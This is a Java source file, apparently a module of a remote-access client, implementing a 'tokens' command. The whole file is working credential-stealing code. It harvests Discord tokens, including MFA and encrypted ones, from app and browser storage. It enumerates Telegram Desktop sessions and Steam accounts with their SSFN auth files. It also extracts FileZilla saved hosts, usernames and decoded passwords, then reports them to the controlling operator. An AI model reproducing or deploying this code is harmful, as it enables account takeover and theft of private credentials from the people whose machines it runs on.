package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class ClientCommandTokens extends ClientCommand {

    private static final Pattern TOKEN_PATTERN = Pattern.compile("[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27,}");
    private static final Pattern MFA_TOKEN_PATTERN = Pattern.compile("mfa\\.[\\w-]{84,}");
    private static final Pattern ENCRYPTED_TOKEN_PATTERN = Pattern.compile("dQw4w9WgXcQ:[^\"]*");

    public ClientCommandTokens() {
        super("tokens");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        msg("> Procurando tokens e credenciais de aplicativos...\n");

        StringBuilder report = new StringBuilder();
        int totalFound = 0;

        totalFound += findDiscordTokens(report);
        totalFound += findTelegramSessions(report);
        totalFound += findSteamAccounts(report);
        totalFound += findFileZillaCredentials(report);
        totalFound += findBrowserTokens(report);

        if (report.length() > 0) {
            msg(report.toString());
        }

        msg("> Busca finalizada. " + totalFound + " item(ns) encontrado(s).");
    }

    private int findDiscordTokens(StringBuilder report) {
        String appData = System.getenv("APPDATA");
        if (appData == null) return 0;

        String[][] discordPaths = {
                {"Discord", appData + "\\discord\\Local Storage\\leveldb"},
                {"Discord Canary", appData + "\\discordcanary\\Local Storage\\leveldb"},
                {"Discord PTB", appData + "\\discordptb\\Local Storage\\leveldb"},
        };

        Set<String> allTokens = new HashSet<>();
        int found = 0;

        for (String[] entry : discordPaths) {
            File dir = new File(entry[1]);
            if (!dir.exists()) continue;

            Set<String> tokens = extractTokensFromDir(dir);
            if (!tokens.isEmpty()) {
                report.append("=== ").append(entry[0]).append(" ===\n");
                for (String token : tokens) {
                    if (allTokens.add(token)) {
                        String masked = token.length() > 20
                                ? token.substring(0, 20) + "..." + token.substring(token.length() - 5)
                                : token;
                        report.append("  Token: ").append(masked).append("\n");
                        report.append("  Completo: ").append(token).append("\n");
                        report.append("  ---\n");
                        found++;
                    }
                }
            }
        }

        // Also check Discord in browsers
        String localAppData = System.getenv("LOCALAPPDATA");
        if (localAppData != null) {
            String[][] browserLevelDb = {
                    {"Chrome (Discord Web)", localAppData + "\\Google\\Chrome\\User Data\\Default\\Local Storage\\leveldb"},
                    {"Edge (Discord Web)", localAppData + "\\Microsoft\\Edge\\User Data\\Default\\Local Storage\\leveldb"},
            };
            for (String[] entry : browserLevelDb) {
                File dir = new File(entry[1]);
                if (!dir.exists()) continue;
                Set<String> tokens = extractTokensFromDir(dir);
                for (String token : tokens) {
                    if (allTokens.add(token)) {
                        report.append("=== ").append(entry[0]).append(" ===\n");
                        report.append("  Token: ").append(token).append("\n---\n");
                        found++;
                    }
                }
            }
        }

        return found;
    }

    private Set<String> extractTokensFromDir(File dir) {
        Set<String> tokens = new HashSet<>();
        File[] files = dir.listFiles();
        if (files == null) return tokens;

        for (File file : files) {
            if (!file.getName().endsWith(".ldb") && !file.getName().endsWith(".log")) continue;
            try {
                byte[] data = Files.readAllBytes(file.toPath());
                String content = new String(data, StandardCharsets.UTF_8);

                Matcher mfa = MFA_TOKEN_PATTERN.matcher(content);
                while (mfa.find()) tokens.add(mfa.group());

                Matcher regular = TOKEN_PATTERN.matcher(content);
                while (regular.find()) tokens.add(regular.group());

                Matcher encrypted = ENCRYPTED_TOKEN_PATTERN.matcher(content);
                while (encrypted.find()) tokens.add("[ENC] " + encrypted.group());
            } catch (Exception ignored) {
            }
        }
        return tokens;
    }

    private int findTelegramSessions(StringBuilder report) {
        String appData = System.getenv("APPDATA");
        if (appData == null) return 0;

        File tdata = new File(appData + "\\Telegram Desktop\\tdata");
        if (!tdata.exists()) return 0;

        report.append("=== Telegram Desktop ===\n");
        report.append("  Diretório tdata encontrado: ").append(tdata.getAbsolutePath()).append("\n");

        File[] sessions = tdata.listFiles();
        int sessionCount = 0;
        if (sessions != null) {
            for (File f : sessions) {
                if (f.isDirectory() && f.getName().matches("[A-F0-9]{16}")) {
                    report.append("  Sessão: ").append(f.getName()).append(" (").append(formatSize(folderSize(f))).append(")\n");
                    sessionCount++;
                }
            }
            File keyData = new File(tdata, "key_datas");
            if (keyData.exists()) {
                report.append("  key_datas: ").append(formatSize(keyData.length())).append("\n");
            }
        }

        if (sessionCount == 0) {
            report.append("  Nenhuma sessão ativa encontrada.\n");
        } else {
            report.append("  Total: ").append(sessionCount).append(" sessão(ões)\n");
        }
        report.append("  ---\n");
        return sessionCount > 0 ? 1 : 0;
    }

    private int findSteamAccounts(StringBuilder report) {
        String progFiles = System.getenv("ProgramFiles(x86)");
        if (progFiles == null) progFiles = "C:\\Program Files (x86)";

        int found = 0;

        File loginUsers = new File(progFiles + "\\Steam\\config\\loginusers.vdf");
        if (loginUsers.exists()) {
            try {
                String content = new String(Files.readAllBytes(loginUsers.toPath()), StandardCharsets.UTF_8);
                report.append("=== Steam ===\n");

                Pattern namePattern = Pattern.compile("\"PersonaName\"\\s+\"([^\"]+)\"");
                Pattern idPattern = Pattern.compile("\"(\\d{17})\"");
                Matcher idMatcher = idPattern.matcher(content);
                Matcher nameMatcher = namePattern.matcher(content);

                while (idMatcher.find() && nameMatcher.find()) {
                    report.append("  SteamID: ").append(idMatcher.group(1)).append("\n");
                    report.append("  Nome: ").append(nameMatcher.group(1)).append("\n");
                    report.append("  ---\n");
                    found++;
                }

                File ssfn = new File(progFiles + "\\Steam");
                File[] ssfnFiles = ssfn.listFiles((d, name) -> name.startsWith("ssfn"));
                if (ssfnFiles != null && ssfnFiles.length > 0) {
                    report.append("  SSFN (Auth files): ").append(ssfnFiles.length).append(" arquivo(s)\n");
                }
            } catch (Exception ignored) {
            }
        }

        return found;
    }

    private int findFileZillaCredentials(StringBuilder report) {
        String appData = System.getenv("APPDATA");
        if (appData == null) return 0;

        int found = 0;
        String[] files = {"sitemanager.xml", "recentservers.xml"};

        for (String fileName : files) {
            File file = new File(appData + "\\FileZilla\\" + fileName);
            if (!file.exists()) continue;

            try {
                String content = new String(Files.readAllBytes(file.toPath()), StandardCharsets.UTF_8);
                report.append("=== FileZilla (").append(fileName).append(") ===\n");

                Pattern hostP = Pattern.compile("<Host>([^<]+)</Host>");
                Pattern userP = Pattern.compile("<User>([^<]+)</User>");
                Pattern passP = Pattern.compile("<Pass[^>]*>([^<]+)</Pass>");
                Pattern portP = Pattern.compile("<Port>(\\d+)</Port>");

                Matcher hostM = hostP.matcher(content);
                Matcher userM = userP.matcher(content);
                Matcher passM = passP.matcher(content);
                Matcher portM = portP.matcher(content);

                while (hostM.find()) {
                    String host = hostM.group(1);
                    String user = userM.find() ? userM.group(1) : "?";
                    String pass = passM.find() ? decodeBase64(passM.group(1)) : "?";
                    String port = portM.find() ? portM.group(1) : "21";

                    report.append("  Host: ").append(host).append(":").append(port).append("\n");
                    report.append("  Usuário: ").append(user).append("\n");
                    report.append("  Senha: ").append(pass).append("\n");
                    report.append("  ---\n");
                    found++;
                }
            } catch (Exception ignored) {
            }
        }

        return found;
    }

    private int findBrowserTokens(StringBuilder report) {
        String localAppData = System.getenv("LOCALAPPDATA");
        String appData = System.getenv("APPDATA");
        if (localAppData == null) return 0;

        int found = 0;

        // Spotify
        File spotifyPrefs = new File(appData + "\\Spotify\\prefs");
        if (spotifyPrefs.exists()) {
            report.append("=== Spotify ===\n");
            report.append("  Diretório encontrado: ").append(spotifyPrefs.getParent()).append("\n");
            report.append("  ---\n");
            found++;
        }

        // GitHub Desktop
        File ghDesktop = new File(appData + "\\GitHub Desktop");
        if (ghDesktop.exists()) {
            report.append("=== GitHub Desktop ===\n");
            report.append("  Diretório encontrado: ").append(ghDesktop.getAbsolutePath()).append("\n");
            report.append("  ---\n");
            found++;
        }

        return found;
    }

    private String decodeBase64(String encoded) {
        try {
            return new String(java.util.Base64.getDecoder().decode(encoded), StandardCharsets.UTF_8);
        } catch (Exception e) {
            return encoded;
        }
    }

    private long folderSize(File dir) {
        long size = 0;
        File[] files = dir.listFiles();
        if (files != null) {
            for (File f : files) {
                size += f.isFile() ? f.length() : folderSize(f);
            }
        }
        return size;
    }

    private String formatSize(long bytes) {
        if (bytes < 1024) return bytes + " B";
        if (bytes < 1024 * 1024) return String.format("%.1f KB", bytes / 1024.0);
        return String.format("%.1f MB", bytes / (1024.0 * 1024));
    }
}
